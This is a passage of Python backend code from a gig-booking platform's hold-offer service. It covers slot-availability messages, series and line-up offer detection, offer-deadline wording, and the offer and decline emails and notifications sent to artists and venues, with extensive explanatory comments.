    matching = _list_matching_open_slots(db, gig_id, artist_id)
    if not picked:
        return matching, None, None

    picked = int(picked)
    only = [s for s in matching if int(s["id"]) == picked]
    if only:
        return only, picked, None
    still_open = any(int(s["id"]) == picked
                     for s in _list_open_hold_slots(db, gig_id))
    if still_open:
        return [], picked, "retyped"
    # Open or not, is the row even THERE? A missing row is not a taken
    # slot, and saying so was the bug this split exists for.
    exists = db.execute(
        _t("SELECT 1 FROM gig_slots WHERE id = :sid AND gig_id = :g"),
        {"sid": picked, "g": gig_id}).first()
    return [], picked, ("filled" if exists else "gone")


#: One sentence per reason an offered slot cannot be taken, in one place.
#:
#: Four surfaces say this -- the acceptance handler's refusal, the email
#: link's landing page, the Pending Offers banner and the gig modal's
#: panel -- and before 2026-11-27 three of them had their own wording and
#: all of them said "filled" for every reason. `offered_slots` names the
#: reason; this names what the act is told, so the two cannot drift.
_PICKED_SLOT_MESSAGES = {
    "filled": ("The slot the venue picked for you has already been taken. "
               "Nothing has been booked \u2014 the venue will be in touch if "
               "they can still fit you in."),
    "retyped": ("This slot has changed since you were invited and no longer "
                "matches your act. Nothing has been booked \u2014 the venue "
                "will be in touch."),
    "gone": ("The venue has changed this night, and the slot you were "
             "offered is no longer part of it. Nothing has been booked "
             "\u2014 the venue will be in touch if they can still fit you "
             "in."),
}

#: The heading above that sentence, same keys.
_PICKED_SLOT_HEADINGS = {
    "filled": "That slot is taken",
    "retyped": "That slot has changed",
    "gone": "That slot is no longer on the night",
}


def picked_slot_message(reason):
    """What to tell the act, for a reason `offered_slots` returned."""
    return _PICKED_SLOT_MESSAGES.get(
        reason or "", _PICKED_SLOT_MESSAGES["filled"])


def picked_slot_heading(reason):
    return _PICKED_SLOT_HEADINGS.get(
        reason or "", _PICKED_SLOT_HEADINGS["filled"])


def _offer_is_series(row) -> bool:
    """Is this token a SERIES offer, or one night that happens to sit in a
    recurring group?

    2026-11-25. Both sweeps asked `bool(recurring_group_id)`, which is a
    fact about the GIG. A series offer is a fact about the OFFER: one
    token stamped across every eligible gig in the group by
    `_send_next_series_offer_for_type`. `venue_lineup.finalize` mints a
    token PER GIG, so a venue that sends a line-up offer for one night of
    its weekly residency got, on that one token:

      * a reminder listing every other night in the series -- nights the
        act was never offered;
      * on lapse, `_notify_venue_decline_series` ("declined the series");
      * and `_advance_series_bucket_for_artist`, whose dead end is
        `_mark_series_exhausted_and_notify` -- which flips
        `hold_status='exhausted'` on EVERY gig in the group, live offers
        on other nights included, and mails the venue the "open it up to
        all artists" wrap-up that mode exists to prevent.

    `finalized_at` is the line-up marker (the same one
    `_mark_exhausted_and_notify` reads), and the gig count is the
    structural one. Either answer being "one night" means per-gig.
    """
    try:
        if not row["recurring_group_id"]:
            return False
        if int(row["all_finalized"] or 0) == 1:
            return False          # minted by venue_lineup.finalize
        return int(row["token_gig_count"] or 1) > 1
    except Exception:
        # Falls back to the gig's shape, i.e. the old answer.
        try:
            return bool(row["recurring_group_id"])
        except Exception:
            return False


def _hold_is_from_lineup(db, gig_id: int) -> bool:
    """Are this gig's hold rows a VENUE-SENT LINE-UP OFFER rather than the
    platform's cancellation rotation?

    `venue_lineup.finalize` stamps `finalized_at` on every row it sends;
    the rotation leaves it NULL. All rows finalized means nobody is
    queued behind anybody -- the venue picked the act and sent one offer,
    and when it lapses NOTHING happens next unless the venue acts.

    WHY THIS IS ONE FUNCTION AND NOT TWO QUERIES (2026-12-05). It decides
    two things that have to agree: whether `_mark_exhausted_and_notify`
    sends the "your hold ran out of artists -- open it up to all artists"
    email, and whether `_notify_venue_decline` is allowed to PROMISE that
    follow-up. They were decided separately, so the decline notice told a
    hand-booking venue *"We'll let you know when the offer cycle
    finishes"* about a cycle that had already finished and an email that
    the other function had just suppressed (the owner, reading his own
    Activity Center: *"this venue doesn't have this feature, that we go
    to the next artist automatically on the list"*). A sentence
    predicting another function's branch must read that branch, not a
    second copy of its reasoning.

    Falls CLOSED on a read failure -- i.e. "not a line-up offer", the
    rotation's answer, which is the behavior both callers had before this
    existed: an email that reads oddly beats a venue told nothing.
    """
    from sqlalchemy import text
    try:
        row = db.execute(
            text("""SELECT COUNT(*) AS n,
                           SUM(CASE WHEN finalized_at IS NOT NULL
                                    THEN 1 ELSE 0 END) AS fin
                      FROM gig_waitlist
                     WHERE gig_id = :gid AND source = 'hold'"""),
            {"gid": gig_id}
        ).mappings().first() or {}
        n = int(row.get("n") or 0)
        return bool(n and n == int(row.get("fin") or 0))
    except Exception as e:
        logger.warning(f"[HOLD] line-up check failed gig={gig_id}: {e}")
        return False


def _mark_exhausted_and_notify(db, gig_id: int):
    from sqlalchemy import text
    db.execute(
        text("UPDATE gigs SET hold_status = 'exhausted' WHERE id = :gid"),
        {"gid": gig_id}
    )
    db.commit()
    logger.info(f"[HOLD] gig={gig_id} waitlist exhausted")
    # A LINE-UP offer does not get this email (2026-11-24).
    #
    # `hold_exhausted_venue` says "every artist on your hold list has
    # either declined or let the offer expire" and offers "Open it up to
    # all artists, or cancel the slots" -- written for a staged hold list
    # the platform works through. At a venue that books its own line-up
    # there IS no list: `venue_lineup.finalize` sent ONE act ONE slot, the
    # venue has already had the accurate notice naming them
    # (`_notify_venue_decline`, with `reason='expired'` on a lapse -- and
    # since 2026-12-05 that notice reads the SAME `_hold_is_from_lineup`
    # answer, so it no longer promises the email this branch suppresses),
    # and
    # "open it up to all artists" is the single thing that mode exists to
    # prevent -- the same defect as `hold-mgmt.js`'s Release Hold button,
    # which now stands down for the same reason and on the same test.
    #
    # The STATUS still flips: `finalize` lifts `'exhausted'` back to
    # `'active'` when the venue sends again, and that path is tested.
    _from_lineup = _hold_is_from_lineup(db, gig_id)
    if _from_lineup:
        logger.info(f"[HOLD] gig={gig_id} exhausted from a line-up offer — "
                    f"no 'ran out of artists' email (the venue already has "
                    f"the per-act notice)")
        return
    # Fire the venue email + Activity Center notification
    try:
        _notify_venue_exhausted(db, gig_id=gig_id)
    except Exception as e:
        logger.warning(f"[HOLD] exhausted notify failed gig={gig_id}: {e}")


# ──────────────────────────────────────────────────────────────────────
# How long the offer is open, said out loud.
#
# 2026-11-25, the owner, reading a real offer email: the body said *"You
# have 24 hours to accept or decline"* on an offer whose window was SEVEN
# DAYS, and the reminder template says *"12 hours left"* in its subject,
# its headline and its first sentence. All four were written in June when
# 24 hours was the only window there was. `venue_lineup.finalize` has
# taken a per-send window since 2026-11-23 (the owner: *"24 hours is too
# fast. the user might be ok with 2 weeks!"*) and writes it into the
# row's own `offer_expires_at` — so every lineup offer since has been
# mailing the artist a deadline six days earlier than the real one. The
# worse half is the direction: an artist told they have 24 hours either
# rushes or writes the night off, and the venue waits a week for an
# answer the act thought it had already lost.
#
# The row's own two timestamps are the only truthful source (the same
# argument as the reminder midpoint above): `gigs.hold_offer_window_hours`
# is the *rotation's* window and a lineup send does not touch it.
def _fmt_email_date(d) -> str:
    """'Tuesday, December 1, 2026', or the raw value if it will not parse."""
    try:
        from backend.services.email_dispatch import format_email_date as _fed
        return _fed(d)
    except Exception:
        return str(d)


def _fmt_short_date(d) -> str:
    """'Sat, Dec 5' -- the calendar's own spelling, for a line that has an
    artist name in it already and no room for 'Saturday, December 5, 2026'.

    Matches `gfLineupRow.fmtDay`, which is what every row above the venue
    calendar prints, so the Activity Center names a night the same way
    the screen it links to does.
    """
    try:
        from datetime import datetime as _dt
        dd = _dt.strptime(str(d)[:10], "%Y-%m-%d")
        return f"{dd.strftime('%a')}, {dd.strftime('%b')} {dd.day}"
    except Exception:
        return str(d)


def _window_label(hours) -> str:
    """'24 hours' / '2 days' / '1 week' — a duration a person would say.

    Rounds to the unit that reads cleanly; never returns "0 hours" for a
    live offer, because an offer with minutes left still has to be
    described as something an artist can act on.
    """
    try:
        h = float(hours)
    except Exception:
        return "24 hours"
    if h < 1:
        return "less than an hour"
    if h < 1.5:
        return "1 hour"
    # Round to the hour BEFORE the branch, or 47.9999 hours -- what a
    # 48-hour window looks like a fraction of a second after it is sent
    # -- comes out as "48 hours" instead of "2 days".
    _hh = int(round(h))
    if _hh < 48:
        return "%d hours" % _hh
    days = h / 24.0
    weeks = int(round(days / 7.0))
    # A window a venue actually picks (168h, 336h, 720h) reads as weeks.
    # The tolerance is what makes a 167.5h clamped offer still say
    # "1 week" rather than "7 days" -- `clamp_offer_window` shortens a
    # window so the offer cannot outlive the night, by hours.
    if weeks >= 1 and abs(days - weeks * 7) < 0.5:
        return "1 week" if weeks == 1 else "%d weeks" % weeks
    d = int(round(days))
    return "1 day" if d == 1 else "%d days" % d


def _naive_utc(v):
    """A stored timestamp -> naive UTC datetime, or None.

    A stored offer timestamp is naive UTC. Parsed here rather than with
    `new Date(...)`'s equivalent anywhere: reading it as local tells a
    Pacific act its offer has hours more than it does (CLAUDE.md).
    """
    from datetime import datetime as _dt0
    if not v:
        return None
    try:
        _r = str(v).replace("T", " ").split(".")[0].split("+")[0].strip()
        return _dt0.strptime(_r, "%Y-%m-%d %H:%M:%S")
    except Exception:
        return None


def offer_deadline_vars(db, token, gig_id=None, venue_id=None):
    """An offer's deadline, in the three spellings the emails use.

      * `offer_window_label`  -- the whole window ("you have 2 weeks").
      * `time_left_label`     -- what is left of it right now ("3 days
                                 left"), for a reminder or a later notice.
      * `offer_expires_human` -- the moment itself, in the VENUE's clock
                                 (Jul 2026 audit E-H6: a raw UTC string
                                 showed a Pacific act a Nashville venue's
                                 deadline three hours out).

    All three come off the ROW's own `offer_sent_at`/`offer_expires_at`,
    never off `gigs.hold_offer_window_hours` -- that column is the
    cancellation rotation's window, and `venue_lineup.finalize` takes the
    offer window PER SEND without touching it. It stays as the fallback
    for a row with no timestamps at all, which the schema permits.

    Extracted 2026-11-27 so the offer email, its reminder and the
    night-changed notice share one answer. CLAUDE.md counts the places
    that spell an offer's deadline for a reason: the literal "24 hours"
    outlived the fixed window in four of them, because a sentence is not
    a code path and nothing fails when it lies.
    """
    from datetime import datetime as _dt0
    from sqlalchemy import text
    row = {}
    try:
        row = db.execute(
            text("""SELECT offer_expires_at, offer_sent_at, gig_id
                      FROM gig_waitlist WHERE offer_token = :t
                     ORDER BY id DESC LIMIT 1"""),
            {"t": token}).mappings().first() or {}
    except Exception as e:
        logger.warning("[HOLD] deadline lookup failed token=%s: %s",
                       str(token)[:8], e)
    exp_row = row.get("offer_expires_at")
    exp_utc = _naive_utc(exp_row)
    sent_utc = _naive_utc(row.get("offer_sent_at"))

    if exp_row:
        try:
            from datetime import timezone as _tz
            from zoneinfo import ZoneInfo
            from backend.utils import get_venue_timezone_str
            if exp_utc is None:
                raise ValueError("unparseable offer_expires_at")
            _vid = venue_id
            if _vid is None:
                _vid = db.execute(
                    text("SELECT venue_id FROM gigs WHERE id = :gid"),
                    {"gid": gig_id or row.get("gig_id")}).scalar()
            _tz_name = get_venue_timezone_str(db, int(_vid))
            expires_human = exp_utc.replace(tzinfo=_tz.utc).astimezone(
                ZoneInfo(_tz_name)).strftime("%a, %b %d at %I:%M %p %Z")
        except Exception:
            expires_human = str(exp_row).replace(
                "T", " ").split(".")[0] + " UTC"
    else:
        expires_human = "in 24 hours"

    gig_win = None
    try:
        gig_win = db.execute(
            text("""SELECT COALESCE(hold_offer_window_hours, 24) AS w
                      FROM gigs WHERE id = :gid"""),
            {"gid": gig_id or row.get("gig_id")}).scalar()
    except Exception:
        gig_win = None
    if exp_utc and sent_utc and exp_utc > sent_utc:
        window_label = _window_label(
            (exp_utc - sent_utc).total_seconds() / 3600.0)
    else:
        window_label = _window_label(gig_win or 24)
    left_label = _window_label(
        (exp_utc - _dt0.utcnow()).total_seconds() / 3600.0
    ) if exp_utc else window_label
    return {"offer_window_label": window_label,
            "time_left_label": left_label,
            "offer_expires_human": expires_human,
            "expires_at": exp_row}


def _members_off_vars(db, artist_id, day):
    """The three offer-email vars naming who in this act is away.

    `members_off_any` is the positive flag the template's section needs;
    the other two are the sentence, from `member_availability`'s one
    speller so this email, the in-app row and the artist's own booking
    dialog cannot describe one night three ways.

    Returns the flag EMPTY on any failure, which drops the block. Falling
    the other way would be worse than silence: an offer email headed
    "nobody in your line-up is free" when the lookup merely broke is a
    sentence that talks an act out of a night it could have played.
    """
    out = {"members_off_any": "", "members_off_head": "",
           "members_off_body": ""}
    if not day:
        return out
    try:
        from backend.services.member_availability import (
            members_off as _mo, everyone_off as _eo, members_off_notice as _mon)
        off = _mo(db, int(artist_id), str(day)[:10])
        if not off:
            return out
        head, body = _mon([m["name"] for m in off],
                          _eo(db, int(artist_id), str(day)[:10]),
                          for_offer=True)
        if not head:
            return out
        out.update({"members_off_any": "1", "members_off_head": head,
                    "members_off_body": body})
    except Exception as e:
        logger.warning("[HOLD] members-off lookup failed artist=%s day=%s: %s",
                       artist_id, day, e)
    return out


def _send_hold_offer_email(db, gig_id: int, artist_id: int, token: str, is_reminder: bool):
    """Render + send the offer (or reminder) email to the artist via
    SMTP. Template key: hold_offer_artist / hold_offer_reminder_artist.
    Falls back silently if SMTP unconfigured (test/dev)."""
    from sqlalchemy import text
    gig = db.execute(
        text("""SELECT g.id, g.date, g.title, g.venue_id, g.pay, g.notes,
                       g.is_multi_slot, g.start_time, g.end_time,
                       g.artist_type, g.band_formats,
                       g.pay_solo, g.pay_duo, g.pay_trio, g.pay_full_band,
                       v.venue_name
                FROM gigs g JOIN venues v ON v.id = g.venue_id
                WHERE g.id = :gid"""),
        {"gid": gig_id}
    ).mappings().first()
    if not gig:
        return
    artist = db.execute(
        text("""SELECT a.name, a.band_formats, u.email FROM artists a
                LEFT JOIN users u ON u.id = a.user_id WHERE a.id = :aid"""),
        {"aid": artist_id}
    ).mappings().first()
    if not artist or not artist["email"]:
        logger.warning(f"[HOLD] no email on file for artist={artist_id}")
        return

    # What this act is being offered: the type filter, narrowed to the
    # slot the venue picked when there is one. Through `offered_slots`
    # rather than restated here -- this was the only surface that read
    # `picked_slot_id`, and the three that did not showed the act a Book
    # button on slots it was never offered (2026-11-25d).
    #
    # Resolved BEFORE the no-matching-slots branch below, because that
    # branch auto-declines and advances a rotation -- right for a queue,
    # wrong for a hand-picked line-up, where it would throw away the
    # venue's choice and offer the night to somebody it never chose.
    open_slots, _picked_slot, _picked_gone = offered_slots(
        db, gig_id, artist_id, token=token)
    if _picked_slot and _picked_gone:
        # The slot went between Finalize's own check and here. Do not send
        # (it would invite the act to a set that is taken) and do not
        # auto-decline (no queue to advance). Leave the row for the venue
        # to decide again.
        logger.warning(
            "[HOLD] gig=%s artist=%s picked slot %s is %s -- offer NOT sent",
            gig_id, artist_id, _picked_slot, _picked_gone)
        return
    # Narrowing the list rather than branching the copy: every variant
    # below -- pitch, button label, slot table -- already does the right
    # thing for a single slot, so one filter makes the whole email correct
    # instead of three new conditionals.
    # 2026-09-10: removed the `is_multi = bool(gig.get("is_multi_slot"))`
    # local — post-backfill every gig is slot-shaped, so the two downstream
    # `if is_multi and len(open_slots) > 1` checks collapse to just the
    # slot-count check (the actual semantic: "should we render a slot
    # picker vs a single-accept button?").

    # If no slots match this artist's type, don't send a useless offer.
    # Mark the waitlist row declined and advance to the next artist.
    if not open_slots:
        from sqlalchemy import text as _t
        logger.warning(
            f"[HOLD] gig={gig_id} artist={artist_id} has no matching "
            f"open slot — auto-declining + advancing"
        )
        db.execute(
            _t("""UPDATE gig_waitlist SET offer_declined = 1
                  WHERE gig_id = :gid AND artist_id = :aid AND source = 'hold'
                    AND offer_token = :tok"""),
            {"gid": gig_id, "aid": artist_id, "tok": token}
        )
        db.commit()
        send_next_hold_offer(db, gig_id)
        return

    # Build the dynamic template vars
    base_url = "https://gigsfill.com"
    respond_url = f"{base_url}/hold/respond/{token}"  # served via /hold redirect, set up in routes
    decline_url = f"{base_url}/hold/decline/{token}"

    # Compose the slot/pitch text variants
    if len(open_slots) > 1:
        slots_pitch = f"This gig has {len(open_slots)} open slots — pick the one you want."
        accept_label = "Pick a slot →"
        multi_slot_pick_note = ""
    else:
        slots_pitch = "Confirm if you can play it."
        accept_label = "Accept"
        multi_slot_pick_note = ""

    def _pay_label(slot):
        """Render the pay column for a slot, applying the artist's
        per-venue pay override to BOTH flat and door slots:
          - Flat: returns "$<max(slot.pay, override)>"
          - Door: returns "$<max(guarantee, override)> + Y% door"
        Override only counts when preferred_artists row is 'approved'."""
        eff = _effective_pay_for_artist(db, slot, gig["venue_id"], artist_id)
        eff_fmt = f"${int(eff)}" if eff == int(eff) else f"${eff:.2f}"
        if (slot.get("deal_type") or "flat").lower() == "door":
            pct = int(slot.get("door_pct") or 0)
            return f"{eff_fmt} + {pct}% door"
        # TBD when nothing states a figure (2026-11-20). This is the one
        # email the whole pick-then-finalize feature exists to send -- the
        # venue's private invitation to an act it chose by hand -- and it
        # was quoting "$0" for a gig with no price set, because
        # `_effective_pay_for_artist` ends in `float(slot.pay or 0)` like
        # every other money path.
        #
        # Checked BEFORE `quote_for_artist`, not after: that function
        # returns None on a gig with no ladder, and the `or eff_fmt`
        # fallback below is exactly what turned the absence into "$0".
        if (_gp.flat_cents_or_none(dict(gig), dict(slot)) is None
                and not _gp.has_ladder(dict(gig), dict(slot))):
            return _gp.PAY_TBD
        # Per-lineup pricing: this is an offer addressed to ONE artist, so
        # quote the rung they would be paid rather than the gig's flat
        # figure. The override is recovered the same way the blast does it
        # -- `eff` is max(slot.pay, override) -- and passed per rung, so a
        # $250 override cannot undercut a $400 full-band rung.
        _base = float(slot.get("pay") or 0)
        _q_pay, _ = _gp.quote_for_artist(
            dict(gig), dict(artist or {}), slot_row=dict(slot),
            override_dollars=(eff if eff > _base else None))
        # `_q_pay` may itself be PAY_TBD -- a gig that prices only Full
        # Band quotes TBD to a solo act -- and that must survive, which
        # `or` does since it is a non-empty string.
        return _q_pay or eff_fmt

    # Build the slots table rows for the offer card
    if len(open_slots) > 1:
        slot_rows_html = ""
        for s in open_slots:
            time_str = f"{_fmt_time(s['start_time'])} – {_fmt_time(s['end_time'])}"
            pay_lbl = _pay_label(s)
            slot_rows_html += (
                f'<tr><td style="padding: 6px 0; font-size: 14px; color: #6b7280;">Slot {s["slot_number"]}</td>'
                f'<td style="padding: 6px 0; font-size: 14px; color: #111827; font-weight: 500;">'
                f'{time_str}  ·  {pay_lbl}</td></tr>'
            )
    else:
        # Single-slot or fall-through gig — one Time + Pay row
        s = open_slots[0] if open_slots else None
        if s:
            time_str = f"{_fmt_time(s['start_time'])} – {_fmt_time(s['end_time'])}"
            pay_str = _pay_label(s)
        else:
            time_str = f"{_fmt_time(gig['start_time'])} – {_fmt_time(gig['end_time'])}"
            base = float(gig["pay"] or 0)
            # Apply override at the gig-pay level too as a safety net
            try:
                from sqlalchemy import text as _t
                row = db.execute(
                    _t("""SELECT pay_dollars_override, pay_cents_override
                          FROM preferred_artists
                          WHERE venue_id = :vid AND artist_id = :aid AND status='approved'"""),
                    {"vid": gig["venue_id"], "aid": artist_id}
                ).mappings().first()
                if row and row.get("pay_dollars_override") is not None:
                    ov = float(row["pay_dollars_override"]) + float(row.get("pay_cents_override") or 0) / 100.0
                    if ov > base:
                        base = ov
            except Exception:
                pass
            pay_str = f"${int(base)}" if base == int(base) else f"${base:.2f}"
        slot_rows_html = (
            f'<tr><td style="padding: 6px 0; font-size: 14px; color: #6b7280;">Time</td>'
            f'<td style="padding: 6px 0; font-size: 14px; color: #111827; font-weight: 500;">{time_str}</td></tr>'
            f'<tr><td style="padding: 6px 0; font-size: 14px; color: #6b7280;">Pay</td>'
            f'<td style="padding: 6px 0; font-size: 14px; color: #059669; font-weight: 600;">{pay_str}</td></tr>'
        )

    # The deadline, in the three spellings the copy needs. One function,
    # because an offer's deadline is read off the ROW and CLAUDE.md's
    # count of the places that spell it is the thing that keeps going
    # wrong -- a second copy here is how "24 hours" survived in four
    # places after the window became venue-chosen.
    _dl = offer_deadline_vars(db, token, gig_id=gig_id,
                              venue_id=int(gig["venue_id"]))
    offer_expires_human = _dl["offer_expires_human"]
    offer_window_label = _dl["offer_window_label"]
    time_left_label = _dl["time_left_label"]

    # "...the offer moves to the next artist on the venue's list" is only
    # true when there IS a next artist. A lineup offer (`finalize`) flips
    # exactly the picked rows to `source='hold'` with `offer_sent=1`, so
    # nothing is queued behind it: the night simply reopens for the venue
    # to offer again. Two POSITIVE flags from the one condition, because
    # this renderer has no `{{^var}}` pass -- an inverted section mails as
    # literal text (CLAUDE.md).
    try:
        _next_up = db.execute(
            text("""SELECT 1 FROM gig_waitlist
                    WHERE gig_id = :gid AND source = 'hold'
                      AND offer_sent = 0 AND offer_declined = 0
                    LIMIT 1"""),
            {"gid": gig_id}
        ).first()
    except Exception:
        _next_up = None
    rotation_next = "1" if _next_up else ""
    rotation_none = "" if _next_up else "1"

    template_key = "hold_offer_reminder_artist" if is_reminder else "hold_offer_artist"
    # BUG FIX (Jul 2026 audit): format the date human-friendly ("Friday,
    # March 5, 2026") to match every other transactional email on the
    # platform. Previously rendered the raw ISO ("2026-03-05") which
    # looked amateurish and made it harder for artists to parse the day.
    try:
        from backend.services.email_dispatch import format_email_date as _fed
        _date_display = _fed(gig["date"])
    except Exception:
        _date_display = str(gig["date"])
    vars_dict = {
        # The act type and lineup on every gig email (2026-11-15).
        # One helper, so a hold offer about an open gig names the
        # lineups on offer and an accept/decline names what was booked.
        **_gp.email_lineup_vars(db, gig_id, artist_id=artist_id),
        "artist_name": artist["name"] or "there",
        "venue_name": gig["venue_name"] or "the venue",
        "date": _date_display,
        "title": gig.get("title") or "",
        "slots_pitch": slots_pitch,
        "multi_slot_pick_note": multi_slot_pick_note,
        "accept_label": accept_label,
        "respond_url": respond_url,
        "decline_url": decline_url,
        "slots_table_rows": slot_rows_html,
        "offer_expires_human": offer_expires_human,
        "offer_window_label": offer_window_label,
        "time_left_label": time_left_label,
        "rotation_next": rotation_next,
        "rotation_none": rotation_none,
        # WHO IN THIS ACT IS MARKED OFF THAT NIGHT (2026-12-06).
        #
        # `finalize` used to refuse the send outright when everybody was
        # away, which made the venue's Offer Slot button a no-op with
        # nothing on screen (gig 790). The owner's rule is that the
        # information travels with the offer instead: *"the band is
        # notified and can make a decision ... or they can simply decline
        # the offer knowing someone is marked out"*.
        #
        # A POSITIVE flag, because this renderer has no `{{^var}}` pass
        # and an inverted section mails as literal text (CLAUDE.md) --
        # and plain text rather than composed HTML, so the member names
        # are escaped by the renderer like any other user-entered value.
        # Naming it `*_html` would hand that job back to this function.
        **_members_off_vars(db, artist_id, gig.get("date")),
    }
    # 2026-08-12: pull venue detail vars (address, capacity, stage,
    # sound, lighting, arrival, bar/food tabs, notes) so the private
    # hold-offer email carries the same rig/logistics detail the
    # cancellation-blast email already includes. Previously the offer
    # was a bare "venue+date+pay" email while every random preferred
    # artist on a cancel blast got the full picture — backwards, since
    # the hold offer is the venue's PRIVATE first-look invitation and
    # deserves MORE context, not less. Silent no-op on lookup failure
    # so the offer still sends with the base vars if the fetch errors.
    try:
        from backend.services.email_dispatch import _fetch_venue_detail_vars
        _venue_vars = _fetch_venue_detail_vars(
            db, gig["venue_id"], gig_notes=gig.get("notes") or "",
            gig_id=gig.get("id")
        )
        if _venue_vars:
            vars_dict.update(_venue_vars)
    except Exception as _vve:
        logger.warning(f"[HOLD] venue-detail lookup failed gig={gig_id}: {_vve}")
    # Fan out hold-offer email to every artist entity user (Jun 2026 audit).
    # Previously only the artist row's primary user got the email, so a
    # band where the secondary booker (not the original signup) handles
    # offers would silently miss the entire hold cycle. Falls back to the
    # primary email if entity-user lookup returns nothing (e.g. solo).
    try:
        from backend.utils import get_all_entity_users as _gaeu
        _artist_users = _gaeu(db, "artist", artist_id) or []
        _emails = sorted({u["email"] for u in _artist_users if u.get("email")})
    except Exception as _aue:
        logger.warning(f"[HOLD] entity-user fan-out lookup failed artist={artist_id}: {_aue}")
        _emails = []
    if not _emails:
        _emails = [artist["email"]]
    for _to in _emails:
        # ARTIST-facing: a demo venue's offer must not reach a real act.
        _dispatch_template(db, to_email=_to, template_key=template_key,
                           vars=vars_dict, venue_id=gig.get("venue_id"))
    # Activity Center notification — drop a record for every user with
    # artist access so they see "1 pending offer" in their dropdown even
    # when they're not on the book-gigs page. Banner on book-gigs is the
    # primary surface; this is the backup channel.
    if not is_reminder:
        # The act is named in the TITLE so a user with several acts can
        # tell at a glance which one was offered the night, and named
        # again in the BODY because that is the only string either
        # renderer substitutes a link into. `_date_display`, not the raw
        # `gig['date']`, for the same reason the email uses it.
        #
        # It states the fact and sends nobody anywhere. The Activity
        # Center is per USER, not per entity, and `activity-center.js`
        # loads on the venue page too -- so on an account that owns a
        # venue AND an act (every demo, and some real ones) the venue
        # reads this very row. 2026-11-28, the owner, reading it there:
        # *"venue user doesnt need to see where the artist should click
        # to respond"*. The act's own route back is the Respond link the
        # renderer draws when `!isVenue`; a sentence cannot be gated on
        # the reader, so it carries no navigation at all.
        _act = artist["name"] or "Your act"
        _ven = gig["venue_name"] or "the venue"
        # And who is marked off, in the same row rather than a second one
        # (2026-12-06). The email carries this too; the in-app line is the
        # channel for an act that reads its offers on the calendar rather
        # than in a mailbox, and a separate notification would read as two
        # events for one offer -- the merged-row mistake inverted.
        _mo_body = (vars_dict.get("members_off_body") or "").strip()
        _create_artist_notification(
            db, artist_id,
            f"{_act} — offer from {_ven} for {_date_display}",
            f"{_act} has {offer_window_label} to accept or decline "
            f"{_ven}'s offer for {_date_display}."
            + (f" {_mo_body}" if _mo_body else ""),
            gig_id=gig_id, venue_id=gig["venue_id"]
        )


def _clear_hold_offer_notification(db, row):
    """The act has answered, so the offer's own row goes.

    2026-12-01, the owner: *"artist user addressed this, no need to keep
    this notice as it is now irrelevant."* The `hold_offer` row carries a
    *"Respond to this offer"* link, and it was written in four places and
    deleted in none -- so after booking it pointed at a night the act had
    already taken, and after declining at an offer that no longer existed.

    A SERIES offer carries no `gig_id` (one token spans every night in the
    group, and naming one of them would offer a date the act was never
    offered alone), so the scope follows the offer's own shape.

    The VENUE's copies are left alone. `venue_lineup` writes `hold_offer`
    rows to the venue team as well, and theirs is a record of what was
    sent rather than a prompt -- the Respond link is gated on
    `!this.isVenue`. They are cleared when the night itself is, by
    `gig_cleanup`.
    """
    try:
        from backend.services.notification_service import clear_actioned
        # Bracket-indexed, never `.get`: this is a raw row and `.get`
        # belongs to dicts (CLAUDE.md). The absence of a `gig_id` IS the
        # series discriminator -- it is what `_create_artist_notification`
        # leaves off for a series offer -- so no second lookup is needed.
        gid = row["gig_id"]
        clear_actioned(db, "hold_offer", artist_id=row["artist_id"],
                       gig_id=gid or None, gig_is_null=not gid)
    except Exception as err:
        logger.warning("[HOLD] offer answered but its notification stayed: "
                       "%s", err)


def _create_artist_notification(db, artist_id: int, title: str, body: str,
                                gig_id: int = None, venue_id: int = None):
    """Activity Center entry for every user with access to this artist.

    `artist_id` is BOTH the fan-out key and a column on the row, and it
    was passed only as the former until 2026-11-28. One user can own
    several acts -- so every hold-offer line read *"Offer from <venue> --
    <date>"* with no act named, and the owner of three could not tell
    which of them had been offered the night. The row's `artist_id` is
    also what `/api/notifications` joins `artists.name` off, and what
    both renderers need before they will hyperlink the act or draw a
    Respond link that cannot guess. Same rule as every other endpoint
    that must not resolve an act by itself: name the act on screen.

    The fan-out and the audience stamp both come from
    `notify_artist_team` rather than a loop written out here: the loop
    was one of twenty copies, and what every copy left off was the stamp
    that keeps the act's second-person copy off the venue's page.
    """
    try:
        from backend.services.notification_service import notify_artist_team
        notify_artist_team(db, int(artist_id), "hold_offer", title, body,
                           gig_id=gig_id, venue_id=venue_id)
        db.commit()
    except Exception as e:
        logger.warning(f"[HOLD] artist notification failed for artist={artist_id}: {e}")


def _notify_venue_decline(db, gig_id: int, artist_id: int, reason: str,
                          artist_note: str = None):
    from sqlalchemy import text
    gig = db.execute(
        text("""SELECT g.date, g.venue_id, v.venue_name FROM gigs g
                JOIN venues v ON v.id = g.venue_id WHERE g.id = :gid"""),
        {"gid": gig_id}
    ).mappings().first()
    artist = db.execute(
        text("SELECT name FROM artists WHERE id = :aid"), {"aid": artist_id}
    ).mappings().first()
    venue_users = _venue_emails(db, gig["venue_id"])
    if not venue_users:
        return
    # IS THERE A NEXT ARTIST QUEUED -- asked the way the rotation itself
    # asks it (2026-12-05).
    #
    # This runs BEFORE `send_next_hold_offer`, so the sentence it feeds is
    # a PREDICTION of that function's next move, and the old query asked
    # a looser question than the rotation does: any unsent, undeclined
    # hold row. The rotation offers per artist_type BUCKET -- the act must
    # match an OPEN slot's type, and that type must have no offer already
    # in flight -- so a queue whose only remaining act is a DJ on a night
    # whose open slot wants a Live Band produced *"We've moved on to
    # <DJ>"* and then nobody was asked at all. The same dead-end shape as
    # the note below it, which is what sent me here.
    #
    # Both extra conditions are read off the same two tables
    # `send_next_hold_offer` reads; a lapsed row is already marked
    # declined by the time either caller gets here, so the in-flight test
    # does not see the act that just lapsed.
    next_q = None
    try:
        next_q = db.execute(
            text("""SELECT a.name FROM gig_waitlist wl
                    JOIN artists a ON a.id = wl.artist_id
                    WHERE wl.gig_id = :gid AND wl.source='hold'
                      AND wl.offer_sent = 0 AND wl.offer_declined = 0
                      AND a.artist_type IN (
                            SELECT DISTINCT artist_type FROM gig_slots
                             WHERE gig_id = :gid AND status = 'open'
                               AND artist_type IS NOT NULL)
                      AND NOT EXISTS (
                            SELECT 1 FROM gig_waitlist f
                              JOIN artists fa ON fa.id = f.artist_id
                             WHERE f.gig_id = :gid AND f.source = 'hold'
                               AND f.offer_sent = 1 AND f.offer_declined = 0
                               AND fa.artist_type = a.artist_type)
                    ORDER BY wl.position ASC LIMIT 1"""),
            {"gid": gig_id}
        ).mappings().first()
    except Exception as _nq:
        # No name means the "nobody else" arm, which is the arm that tells
        # the venue to act. Guessing the other way leaves them waiting on
        # an email about an artist who may never be asked.
